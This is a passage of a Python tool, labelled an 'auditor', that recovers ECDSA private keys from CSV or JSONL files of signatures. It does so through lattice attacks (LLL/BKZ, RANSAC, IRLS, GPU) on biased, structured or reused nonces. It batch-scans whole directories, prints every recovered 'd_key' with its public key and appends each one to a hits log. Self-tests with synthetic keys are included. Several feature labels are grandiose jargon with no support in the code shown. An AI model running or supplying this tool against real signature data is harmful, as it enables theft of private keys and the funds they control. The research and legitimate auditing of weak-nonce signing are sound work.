                    et = [(sl_t[i + 2] - 2 * sl_t[i + 1] + sl_t[i]) % N_ORDER for i in range(len(sl_t) - 2)]
                    eu = [(sl_u[i + 2] - 2 * sl_u[i + 1] + sl_u[i]) % N_ORDER for i in range(len(sl_u) - 2)]
                elif em == "GLV_LAMBDA":
                    et = [(t * GLV_LAMBDA) % N_ORDER for t in sl_t]
                    eu = [(u * GLV_LAMBDA) % N_ORDER for u in sl_u]
                elif em == "GLV_LAMBDA2":
                    et = [(t * GLV_LAMBDA2) % N_ORDER for t in sl_t]
                    eu = [(u * GLV_LAMBDA2) % N_ORDER for u in sl_u]
                else:  # Z_CORR_MINUS
                    sl_z = data["z_list"][w0:w1]
                    et = sl_t
                    eu = [(u - z) % N_ORDER for u, z in zip(sl_u, sl_z)]
                ex_res = auto_solve_msb_leak(et, eu, d_approx=br["d_approx"])
                if ex_res is None and em == "DRIFT_LAG1" and len(et) >= 30:
                    # Unknown constant step Delta cancels in 2nd differences (H78 noisy linear counter!)
                    et2 = [(et[i + 1] - et[i]) % N_ORDER for i in range(len(et) - 1)]
                    eu2 = [(eu[i + 1] - eu[i]) % N_ORDER for i in range(len(eu) - 1)]
                    # Center signed difference noise (-E..+E) by shifting +B/2 inside auto_solve_msb_leak
                    ex_res = auto_solve_msb_leak(et2, [(u + (N_ORDER >> 9)) % N_ORDER for u in eu2], d_approx=br["d_approx"])
                    if ex_res is not None:
                        em = "DIFF2_NOISY_STEP"
                if ex_res is not None:
                    d_ex, l_bits, n_in, m_chk, m_name = ex_res
                    dt_ex = time.perf_counter() - t0_ex
                    det_s = (
                        f"d_key     : 0x{d_ex:064x}\n"
                        f"pubkey    : {d_to_pubkey_hex(d_ex)}\n"
                        f"Method    : {em} -> {m_name} ({l_bits}b effective)\n"
                        f"Consensus : {n_in} / {m_chk} inliers"
                    )
                    print(f"\n  >>> [HIT CLOSED-LOOP {em}] SOLVED in {dt_ex:.2f}s!")
                    for ln in det_s.splitlines():
                        print("     ", ln)
                    append_hit_log(out_log, csv_path, f"CLOSED_LOOP_{em}", det_s)
                    return True
            elif br["verdict"] == "MSB_LEAK":
                t0_msb = time.perf_counter()
                msb_res = auto_solve_msb_leak(sl_t, sl_u, d_approx=br["d_approx"])
                if msb_res is not None:
                    d_msb, l_bits, n_in, m_chk, m_name = msb_res
                    dt_msb = time.perf_counter() - t0_msb
                    det_s = (
                        f"d_key     : 0x{d_msb:064x}\n"
                        f"pubkey    : {d_to_pubkey_hex(d_msb)}\n"
                        f"Method    : {m_name} ({l_bits}-bit MSB leak)\n"
                        f"Consensus : {n_in} / {m_chk} inliers < N >> {l_bits}"
                    )
                    print(f"\n  >>> [HIT CLOSED-LOOP {m_name}] {l_bits}-bit MSB SOLVED in {dt_msb:.2f}s!")
                    for ln in det_s.splitlines():
                        print("     ", ln)
                    append_hit_log(out_log, csv_path, f"CLOSED_LOOP_{m_name}_{l_bits}b", det_s)
                    return True
            elif br["verdict"].startswith("NONCONVEX_"):
                # Non-convex h-modal leak: multiplying (t, u) by h collapses all h modes into 1 MSB peak!
                t0_nc = time.perf_counter()
                h_mul = bh_k
                t_hm = [(t * h_mul) % N_ORDER for t in sl_t]
                u_hm = [(u * h_mul) % N_ORDER for u in sl_u]
                # Try h_mul candidate d_approx roots: (sub_bin / h_mul + k/h_mul) * N
                nc_res = None
                for branch in range(h_mul):
                    frac_b = ((br["sub_bin"] / float(1 << 23)) + float(branch)) / float(h_mul)
                    d_ap_b = int(round(frac_b * float(N_ORDER))) % N_ORDER
                    nc_res = auto_solve_msb_leak(t_hm, u_hm, d_approx=d_ap_b)
                    if nc_res is not None:
                        break
                if nc_res is not None:
                    d_nc, l_bits, n_in, m_chk, m_name = nc_res
                    dt_nc = time.perf_counter() - t0_nc
                    det_s = (
                        f"d_key     : 0x{d_nc:064x}\n"
                        f"pubkey    : {d_to_pubkey_hex(d_nc)}\n"
                        f"Method    : {m_name} (non-convex h={h_mul} modal -> {l_bits}b scaled MSB)\n"
                        f"Consensus : {n_in} / {m_chk} inliers"
                    )
                    print(f"\n  >>> [HIT CLOSED-LOOP NONCONVEX h={h_mul}] SOLVED in {dt_nc:.2f}s!")
                    for ln in det_s.splitlines():
                        print("     ", ln)
                    append_hit_log(out_log, csv_path, f"CLOSED_LOOP_NONCONVEX_H{h_mul}", det_s)
                    return True
            elif br["verdict"].startswith("MODULAR_"):
                t0_sc = time.perf_counter()
                v_str = br["verdict"]
                if "LSB_C=" in v_str:
                    hc = int(v_str.split("LSB_C=")[1].split()[0])
                elif "192" in v_str:
                    hc = 192
                elif "1000" in v_str:
                    hc = 1000
                else:
                    hc = 64
                sc_res = auto_solve_small_cdiv(sl_t, sl_u, d_approx=br["d_approx"], hint_c=hc)
                if sc_res is not None:
                    d_sc, c_sc, r0_sc, n_in, m_chk = sc_res
                    dt_sc = time.perf_counter() - t0_sc
                    det_s = (
                        f"d_key     : 0x{d_sc:064x}\n"
                        f"pubkey    : {d_to_pubkey_hex(d_sc)}\n"
                        f"Divisor C : {c_sc} (r0 = {r0_sc}, 0b MSB!)\n"
                        f"Consensus : {n_in} / {m_chk} inliers matched r0 mod {c_sc}"
                    )
                    print(f"\n  >>> [HIT CLOSED-LOOP SMALL-CDIV] C={c_sc} SOLVED in {dt_sc:.2f}s!")
                    for ln in det_s.splitlines():
                        print("     ", ln)
                    append_hit_log(out_log, csv_path, f"CLOSED_LOOP_SMALL_CDIV_{c_sc}", det_s)
                    return True
            append_hit_log(out_log, csv_path, f"GPU_XRAY_{br['verdict']}", det)

    # Step 3: Sweep C-Divisor catalog
    catalog = build_c_catalog(extra_c or [])
    print(f"[3/3] Sweeping {len(catalog)} C-Divisor candidates (draws/C = {draws_per_c})...")

    solved = False
    for idx, (name, c_val) in enumerate(catalog, 1):
        c_bits = math.log2(c_val)
        # > 64-bit smooth divisors (e.g. 5N-21 = 70.51 bits): solve via CPU IRLS in ~3 ms!
        if c_val >= (1 << 64):
            t0 = time.perf_counter()
            d_rec, r0_rec, n_in, n_out, rests, dt_i = cdiv_irls_attack(
                data["t_list"][: min(n, 80)],
                data["u_list"][: min(n, 80)],
                c_val,
                max_restarts=min(draws_per_c, 600),
                sub_m=5,
                seed=42,
            )
            if d_rec is not None:
                det = (
                    f"d_key     : 0x{d_rec:064x}\n"
                    f"pubkey    : {d_to_pubkey_hex(d_rec)}\n"
                    f"r0        : {r0_rec} (0x{r0_rec:x})\n"
                    f"Consensus : {n_in} inliers / {n_out} suppressed outliers"
                )
                print(f"\n  >>> [HIT {idx}/{len(catalog)}] {name} ({c_bits:.2f}b) SOLVED via CPU IRLS in {dt_i:.3f}s!")
                for ln in det.splitlines():
                    print("     ", ln)
                append_hit_log(out_log, csv_path, f"CPU_IRLS {name} (C={c_val})", det)
                solved = True
                break
            else:
                print(f"  [{idx:2d}/{len(catalog)}] {name:16s} ({c_bits:5.2f}b) -> not found ({dt_i:.3f}s, CPU IRLS)")
            continue

        # Standard GPU Batched RANSAC-LLL for 2^16 <= C < 2^64
        # Scale draws down automatically for huge C (dim <= 10 needs far fewer draws!)
        eff_draws = draws_per_c if c_bits <= 26.0 else max(2000, draws_per_c // 3)

        # Build pass list:
        #   Pass 1 (if n > sub_m + 1): Deterministic tight sliding window (W = sub_m + 1, stride = 1)
        #                              covering 100% of every consecutive block across the entire file
        #                              (or every Toroidal-sorted block when Toroid scores are active!)
        #   Pass 2: Global full-file Weighted/Uniform RANSAC (catches globally scattered inliers)
        sub_m_est = min(18, max(3, int(math.ceil(256.0 / c_bits)) + 3))
        passes = []
        if n > sub_m_est + 1:
            win_sz = sub_m_est + 1
            n_windows = n - win_sz + 1
            # For very large files (> 20k rows), stride cleanly so each C takes <= ~4s
            win_st = 1 if n_windows <= 8000 else max(2, n_windows // 8000)
            eff_wins = (n - win_sz) // win_st + 1
            passes.append(("sliding", ["--window", str(win_sz), "--stride", str(win_st), "--draws", str(eff_wins)]))
        passes.append(("global", ["--draws", str(eff_draws)]))

        dt_g_tot = 0.0
        hit_mode = None
        last_err = ""
        for mode_name, extra_flags in passes:
            cmd = [gpu_bin, target_csv, "--C", str(c_val)] + extra_flags
            if top_k > 0:
                cmd += ["--top-k", str(top_k)]
            if min_cons > 0:
                cmd += ["--min-cons", str(min_cons)]

            t0 = time.perf_counter()
            proc = subprocess.run(cmd, capture_output=True, text=True)
            dt_g_tot += time.perf_counter() - t0
            out = proc.stdout
            last_err = proc.stderr

            if "STATUS    : SOLVED" in out:
                hit_mode = mode_name
                print(f"\n  >>> [HIT {idx}/{len(catalog)}] {name} (C={c_val}, {c_bits:.2f}b) SOLVED ON GPU [{mode_name}] in {dt_g_tot:.3f}s!")
                hit_lines = []
                for line in out.splitlines():
                    if any(k in line for k in ("STATUS", "d_key", "pubkey", "r0", "Consensus")):
                        print("     ", line.strip())
                        hit_lines.append(line.strip())
                append_hit_log(out_log, csv_path, f"GPU_{mode_name.upper()} {name} (C={c_val})", "\n".join(hit_lines))
                solved = True
                break
        if solved:
            break
        reason = "too few sigs" if "ERROR: need at least" in last_err else f"not found ({dt_g_tot:.2f}s)"
        print(f"  [{idx:2d}/{len(catalog)}] {name:16s} ({c_bits:5.2f}b) -> {reason}")

    if not solved:
        print("\n[RESULT] No C-Divisor key leak found across the catalog (signatures appear clean).")
    if tmp_scored_path and not keep_scored and os.path.exists(tmp_scored_path):
        try:
            os.remove(tmp_scored_path)
        except OSError:
            pass
    return solved


def run_self_test() -> None:
    print("=== SELF-TEST A: Clean CSV (r,s,z), hidden C=2^32, 30% random outliers, 0b MSB ===")
    rng = random.Random(2026112801)
    C_a = 1 << 32
    d_a = rng.randrange(1, N_ORDER)
    r0_a = rng.randrange(1, C_a)
    q_max_a = (N_ORDER - r0_a) // C_a
    with tempfile.NamedTemporaryFile("w", suffix=".csv", delete=False) as tf:
        path_a = tf.name
        tf.write("r,s,z\n")
        for _ in range(120):
            r = rng.randrange(1, N_ORDER)
            z = rng.randrange(1, N_ORDER)
            k = rng.randrange(1, N_ORDER) if rng.random() < 0.30 else rng.randrange(1, q_max_a) * C_a + r0_a
            s = (pow(k, -1, N_ORDER) * (z + r * d_a)) % N_ORDER
            tf.write(f"0x{r:064x},0x{s:064x},0x{z:064x}\n")
    try:
        print(f"  [Truth A] d_true = 0x{d_a:064x} | r0_true = {r0_a}")
        ok_a = run_audit(path_a, draws_per_c=5000)
        assert ok_a, "Self-Test A failed!"
    finally:
        for p in (path_a, path_a + ".toroid_scored.csv"):
            if os.path.exists(p):
                os.remove(p)

    print("\n=== SELF-TEST B: Clean CSV (r,s,z), observable s_mod17 bias + hidden C=2^20, 50% outliers ===")
    C_b = 1 << 20
    d_b = rng.randrange(1, N_ORDER)
    r0_b = rng.randrange(1, C_b)
    q_max_b = (N_ORDER - r0_b) // C_b
    with tempfile.NamedTemporaryFile("w", suffix=".csv", delete=False) as tf:
        path_b = tf.name
        tf.write("r,s,z\n")
        for i in range(120):
            if i % 2 == 0:
                # Inlier: hidden C=2^20 in k AND observable side-channel bias (s mod 17 == 3)
                while True:
                    r = rng.randrange(1, N_ORDER)
                    k = rng.randrange(1, q_max_b) * C_b + r0_b
                    s = (rng.randrange(1, N_ORDER // 17) * 17 + 3) % N_ORDER
                    if s == 0:
                        continue
                    z = (s * k - r * d_b) % N_ORDER
                    break
            else:
                r = rng.randrange(1, N_ORDER)
                z = rng.randrange(1, N_ORDER)
                k = rng.randrange(1, N_ORDER)
                s = (pow(k, -1, N_ORDER) * (z + r * d_b)) % N_ORDER
            tf.write(f"0x{r:064x},0x{s:064x},0x{z:064x}\n")
    try:
        print(f"  [Truth B] d_true = 0x{d_b:064x} | r0_true = {r0_b}")
        ok_b = run_audit(path_b, draws_per_c=15000)
        assert ok_b, "Self-Test B failed!"
    finally:
        for p in (path_b, path_b + ".toroid_scored.csv"):
            if os.path.exists(p):
                os.remove(p)
    print("\nALL SELF-TESTS PASSED 100%!")


def main():
    ap = argparse.ArgumentParser(description="Automated Toroid + GPU C-Divisor RANSAC-LLL Auditor")
    ap.add_argument("target", nargs="?", help="Input (r, s, z [, score]) CSV file OR directory of files")
    ap.add_argument("--dir", dest="dir_path", type=str, default="", help="Directory of CSV/TXT/JSONL files to scan sequentially")
    ap.add_argument("--draws", type=int, default=15000, help="GPU RANSAC draws per C candidate (default: 15000)")
    ap.add_argument("--top-k", type=int, default=0, help="Optional Top-K cap (0 = use all rows in VRAM)")
    ap.add_argument("--min-cons", type=int, default=0, help="Optional consensus threshold (0 = auto sub_m + 4)")
    ap.add_argument("--z-thresh", type=float, default=4.0, help="Toroidal Rayleigh Z threshold to enable weights (default: 4.0)")
    ap.add_argument("--extra-c", type=str, default="", help="Comma-separated custom C divisors (dec or 0x hex)")
    ap.add_argument("--out", type=str, default="cdiv_audit_hits.txt", help="File to append all found hits (default: cdiv_audit_hits.txt)")
    ap.add_argument("--use-resnet-v4", action="store_true", help="Run full GPU Toroidal ResNet v4.0 (T^560) for neural scoring instead of fast Rayleigh scan")
    ap.add_argument("--deep-dual", action="store_true", help="Run native C++ OpenMP + GPU 2^23 Dual-Lattice X-Ray + HARM_SUM + DEEP_MF")
    ap.add_argument("--ultra-xray", action="store_true", help="Ultra-deep BKZ-28 GPU X-Ray (catches 4.75b MSB on 150 sigs; auto dead-zone on >=1000 sigs)")
    ap.add_argument("--dead-zone", action="store_true", help="Dead-Zone Closer (256-384 independent BKZ-28 subsets + DEEP_MF for 1k-30k sigs, 4.0-4.5b MSB)")
    ap.add_argument("--insane-xray", action="store_true", help="Insane BKZ-36 (max_loops=2, m=115) single-file deep X-Ray for 150-300 sigs")
    ap.add_argument("--lsb", action="store_true", help="Isolated LSB & Split MSB+LSB X-Ray (C=2,4,8,16,32,64 with BKZ-20/28 + closed-loop solver)")
    ap.add_argument("--full-bits", action="store_true", help="Full 256-bit Mid-Bit sliding window X-Ray (all 15 shifts 16..240 step 16)")
    ap.add_argument("--all-scans", action="store_true", help="Enable full coverage (--deep-dual --ultra-xray --lsb --full-bits --auto-wagner)")
    ap.add_argument("--suspects", type=str, default="cdiv_audit_suspects.txt", help="Log grey-zone suspects (hs>=3.4 or h1/dmf>=4.2) to this file")
    ap.add_argument("--auto-wagner", action="store_true", help="Enable Echelon-3 3.0-bit Wagner 8-sum advisory/integration for >=50k sig files")
    ap.add_argument("--keep-scored", action="store_true", help="Keep generated *.toroid_scored.csv files on disk")
    ap.add_argument("--self-test", action="store_true", help="Run built-in Zero-Knowledge end-to-end self-tests")
    args = ap.parse_args()

    if args.self_test or (not args.target and not args.dir_path):
        run_self_test()
        return

    if args.all_scans:
        args.deep_dual = True
        args.ultra_xray = True
        args.lsb = True
        args.full_bits = True
        args.auto_wagner = True

    extra = []
    if args.extra_c:
        for tok in args.extra_c.split(","):
            tok = tok.strip()
            if tok:
                extra.append(int(tok, 0))

    scan_target = args.dir_path if args.dir_path else args.target
    if os.path.isdir(scan_target):
        exts = (".csv", ".txt", ".jsonl")
        files = sorted(
            os.path.join(scan_target, fn)
            for fn in os.listdir(scan_target)
            if os.path.isfile(os.path.join(scan_target, fn))
            and fn.lower().endswith(exts)
            and not fn.endswith(".toroid_scored.csv")
        )
        if not files:
            print(f"ERROR: No CSV/TXT/JSONL files found in directory: {scan_target}")
            return
        print(f"=== BATCH DIRECTORY AUDIT: {scan_target} ({len(files)} files) ===")
        t_batch = time.perf_counter()
        cross_hits = cross_file_nonce_reuse_scan(files, out_log=args.out)
        hits = [f"CROSS-KEY: {a} <-> {b}" for a, b in cross_hits]
        for idx, fpath in enumerate(files, 1):
            print(f"\n>>> FILE [{idx}/{len(files)}]: {os.path.basename(fpath)}")
            ok = run_audit(
                fpath,
                draws_per_c=args.draws,
                top_k=args.top_k,
                min_cons=args.min_cons,
                z_thresh=args.z_thresh,
                extra_c=extra,
                keep_scored=args.keep_scored,
                out_log=args.out,
                use_resnet_v4=args.use_resnet_v4,
                deep_dual=args.deep_dual,
                ultra_xray=args.ultra_xray,
                dead_zone=args.dead_zone,
                insane_xray=args.insane_xray,
                lsb_scan=args.lsb,
                full_bits=args.full_bits,
                suspects_log=args.suspects,
                auto_wagner=args.auto_wagner,
            )
            if ok:
                hits.append(fpath)
        dt_batch = time.perf_counter() - t_batch
        print("\n================================================================================")
        print(f" BATCH SUMMARY: scanned {len(files)} files in {dt_batch:.2f}s | hits = {len(hits)}")
        if hits and args.out:
            print(f" Saved hits to: {os.path.abspath(args.out)}")
        for h in hits:
            print(f"   [HIT] {h}")
        print("================================================================================")
        return

    run_audit(
        scan_target,
        draws_per_c=args.draws,
        top_k=args.top_k,
        min_cons=args.min_cons,
        z_thresh=args.z_thresh,
        extra_c=extra,
        keep_scored=args.keep_scored,
        out_log=args.out,
        use_resnet_v4=args.use_resnet_v4,
        deep_dual=args.deep_dual,
        ultra_xray=args.ultra_xray,
        dead_zone=args.dead_zone,
        insane_xray=args.insane_xray,
        lsb_scan=args.lsb,
        full_bits=args.full_bits,
        suspects_log=args.suspects,
        auto_wagner=args.auto_wagner,
    )


if __name__ == "__main__":
    main()
